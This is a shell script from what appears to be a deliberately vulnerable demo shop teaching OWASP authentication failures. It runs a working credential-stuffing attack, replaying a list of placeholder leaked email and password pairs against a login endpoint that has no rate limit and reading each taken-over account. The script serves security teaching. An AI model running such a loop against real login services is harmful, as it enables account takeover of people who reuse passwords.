#!/bin/sh
# Scenario 08 - A07 Authentication Failures: credential stuffing.
#
# POST /api/login has no rate limit, no account lock-out and no bot defence. An
# attacker replays a list of credentials leaked from some *other* site; the
# accounts where the victim reused their password are taken over. This script
# replays such a list and uses each winning session to read the account.
# Targets only this demo shop.
#
# Usage: scenarios/08_credential_stuffing.sh [base-url]
#        base-url defaults to http://127.0.0.1:8080
set -eu

BASE="${1:-http://127.0.0.1:8080}"
echo "Target: $BASE"
echo "Replaying a leaked email/password list against POST /api/login"
echo "(no rate limit, no lock-out) ..."
echo

python3 -I - "$BASE" <<'PY'
import http.client, json, sys
from urllib.parse import urlsplit

u = urlsplit(sys.argv[1])
host, port = u.hostname, u.port or 80

# Stand-in for credentials leaked from another breached site. Most are wrong
# here; the ones where the victim reused their password work.
LEAKED = [
    ("anna@example.com", "hunter2"),
    ("anna@example.com", "sonnenschein1"),
    ("ben@example.com", "letmein"),
    ("ben@example.com", "fussball2024"),
    ("clara@example.org", "password1"),
    ("david@example.org", "demo-David-77"),
    ("erin@example.net", "qwerty"),
    ("frank@example.net", "123456"),
    ("greta@example.com", "iloveyou"),
    ("anna@example.com", "Password!"),
]

def attempt(email, password):
    conn = http.client.HTTPConnection(host, port, timeout=10)
    try:
        conn.request("POST", "/api/login", json.dumps({"email": email, "password": password}),
                     {"Content-Type": "application/json"})
        r = conn.getresponse()
        r.read()
        cookie = r.getheader("Set-Cookie")
    finally:
        conn.close()
    if r.status != 200:
        return None
    conn = http.client.HTTPConnection(host, port, timeout=10)
    try:
        conn.request("GET", "/api/me", headers={"Cookie": cookie.split(";")[0]})
        user = json.loads(conn.getresponse().read())["user"]
    finally:
        conn.close()
    return user["name"]

taken = 0
for email, password in LEAKED:
    name = attempt(email, password)
    if name:
        taken += 1
        print("  [TAKEOVER] %-22s -> logged in as %s" % (email, name))
    else:
        print("  [ fail   ] %-22s" % email)

print()
print("%d credentials tried, %d accounts taken over, with no limit and no lock-out."
      % (len(LEAKED), taken))
PY
echo
echo "Done. See docs/scenarios/08-credential-stuffing.en.md for how this would be fixed."
